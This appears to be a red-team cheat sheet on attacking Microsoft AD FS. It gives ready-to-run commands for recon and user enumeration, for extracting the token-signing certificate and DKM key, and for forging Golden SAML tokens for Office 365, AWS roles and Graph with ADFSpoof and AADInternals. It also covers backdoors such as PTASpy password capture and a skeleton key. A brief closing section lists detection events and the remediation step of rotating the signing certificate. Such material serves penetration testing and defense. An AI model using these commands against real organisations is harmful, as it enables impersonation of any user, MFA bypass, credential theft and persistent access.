# Active Directory Federation Services (AD FS) Attacks

AD FS is Microsoft's on-premises federation solution for SSO to cloud and SaaS services (Office 365, Azure, AWS, Salesforce). Compromising AD FS allows forging SAML tokens for any federated user, bypassing MFA and password resets.

## Architecture & Attack Surface

| Component | Location | Attack |
|---|---|---|
| Token-Signing Cert | AD FS server (DPAPI + WID) | Golden SAML |
| DKM Key | Active Directory (LDAP) | DKM extraction |
| Claims Pipeline | AD FS server | MagicWeb / claims injection |
| AD FS DLL chain | `%WinDir%\ADFS\` | FoggyWeb / DLL hijacking |
| Configuration DB | WID (named pipe) | `ADFSDump` / `sqlcmd` |
| AD FS Login Portal | HTTPS `/adfs/ls/` | AiTM phishing / credential relay |
| PTA Agent | AAD Connect server | PTASpy skeleton key |

---

## Reconnaissance & Enumeration

### External Recon (Unauthenticated)

```bash
# Check if domain is federated vs managed
curl -s "https://login.microsoftonline.com/<DOMAIN>/.well-known/openid-configuration" | python3 -m json.tool
curl -s -X POST "https://login.microsoftonline.com/common/GetCredentialType" \
  -H "Content-Type: application/json" \
  -d '{"username":"test@<DOMAIN>"}' | python3 -m json.tool

# Fetch FederationMetadata.xml (token-signing cert & STS endpoints)
curl -s "https://sts.<DOMAIN>/FederationMetadata/2007-06/FederationMetadata.xml"
```

```powershell
# AADInternals external recon
Install-Module AADInternals -Scope CurrentUser
Import-Module AADInternals
Invoke-AADIntReconAsOutsider -Domain '<DOMAIN>' | Format-List
Get-AADIntLoginInformation -Domain '<DOMAIN>'
Invoke-AADIntUserEnumerationAsOutsider -UserName '<USERNAME>@<DOMAIN>'
```

### Internal Recon (Post-Compromise)

```powershell
Get-ADFSProperties | Select-Object HostName, Identifier, DkmContainerDn, AutoCertificateRollover
Get-AdfsCertificate | Select-Object CertificateType, Thumbprint, IsPrimary
Get-AdfsRelyingPartyTrust | Select-Object Name, Identifier, IsEnabled, WSFedEndpoint, SamlEndpoints
(Get-WmiObject Win32_Service -Filter "Name='ADFSSRV'").StartName
```

> The WID named pipe (`\\.\pipe\MICROSOFT##WID\tsql\query`) only accepts the AD FS service account context or `SYSTEM` (not Domain Admins remotely).

---

## Golden SAML (Full Chain)

Golden SAML uses the stolen AD FS token-signing certificate private key to forge valid SAML tokens for any user across all federated relying parties.

### 1. Extract DKM Key & EncryptedPFX

Run `ADFSDump` on the AD FS server as the AD FS service account or `SYSTEM`:

```cmd
ADFSDump.exe /domain:<DOMAIN> /DomainController:<DC_FQDN>
```

Or via `AADInternals` on the AD FS server:

```powershell
Import-Module AADInternals
Export-AADIntADFSSigningCertificate -Path 'C:\temp\signing.pfx'
```

Or query the DKM container directly via LDAP (`CN=CryptoPolicy,CN=<GUID>,CN=ADFS,CN=Microsoft,CN=Program Data,DC=<DOMAIN>,DC=<TLD>`, attributes `thumbnailPhoto` or `l`):

```powershell
$dkmDN = (Get-AdfsProperties).DkmContainerDn
$dkmObject = Get-ADObject -Identity $dkmDN -Properties *
```

### 2. Decrypt & Forge SAML Tokens (`ADFSpoof`)

```bash
# Decrypt EncryptedPFX using DKM key
python3 ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin dump

# Forge Office 365 / Azure SAML 1.1 token
python3 ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin -s sts.<DOMAIN> \
  o365 --upn '<TARGET_USER>@<DOMAIN>' --objectguid '<OBJECT_GUID>'

# Forge AWS SAML 2.0 token
python3 ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin -s sts.<DOMAIN> \
  saml2 --endpoint 'https://signin.aws.amazon.com/saml' \
  --nameidformat 'urn:oasis:names:tc:SAML:2.0:nameid-format:persistent' \
  --nameid '<TARGET_USER>@<DOMAIN>' \
  --rpidentifier 'urn:amazon:webservices' \
  --assertions 'https://aws.amazon.com/SAML/Attributes/Role=arn:aws:iam::<ACCOUNT_ID>:role/<ROLE>,arn:aws:iam::<ACCOUNT_ID>:saml-provider/<PROVIDER>'
```

```powershell
# Forge and use token with AADInternals
$immutableID = [System.Convert]::ToBase64String((Get-ADUser '<TARGET_USER>').ObjectGUID.ToByteArray())
$token = New-AADIntSAMLToken -UserName '<TARGET_USER>@<DOMAIN>' -ImmutableID $immutableID `
  -Issuer 'http://sts.<DOMAIN>/adfs/services/trust' -PfxFileName 'C:\temp\signing.pfx' -PfxPassword ''
$accessToken = Get-AADIntAccessTokenUsingExternalToken -Token $token -Resource 'https://graph.microsoft.com'
```

---

## Persistence & Backdoors

- **MagicWeb:** Replaces `Microsoft.IdentityServer.Diagnostics.dll` in the GAC (`BeginProcessClaims()`) to inject arbitrary claims when a client certificate contains a magic OID.
- **FoggyWeb:** Drops a malicious `version.dll` into `%WinDir%\ADFS\` (DLL search order hijacking) to exfiltrate the WID config, token-signing certs, and execute in-memory .NET payloads over AD FS's own HTTP listener.
- **Claims Rule Injection:** Modify `IssuanceTransformRules` / `IssuanceAuthorizationRules` via `Set-AdfsRelyingPartyTrust` to grant permanent elevated claims or bypass MFA.
- **PTA Skeleton Key (`PTASpy`):** On Azure AD Connect Pass-Through Authentication servers, `Install-AADIntPTASpy` logs cleartext passwords to `C:\PTASpy\PTASpy.csv` and `Set-AADIntPTASkeletonKey` sets a universal backdoor password.

---

## Silver SAML (Entra ID Variant)

When an organization imports an **externally generated certificate** into Entra ID for SAML signing (instead of Entra ID's self-signed cert), compromising that external private key allows forging SAML 2.0 responses directly for Entra ID-federated apps without touching AD FS.

---

## Detection & Remediation

- **Key Event IDs:** `4662` (AD object access on DKM container), `410`/`501` (AD FS Admin log — RP trust & claim rule changes), `4104` (PowerShell script block logging).
- **Remediation:** Rotating the AD FS token-signing certificate **twice in rapid succession** (`Update-AdfsCertificate -CertificateType Token-Signing -Urgent`) is required to invalidate forged Golden SAML tokens.
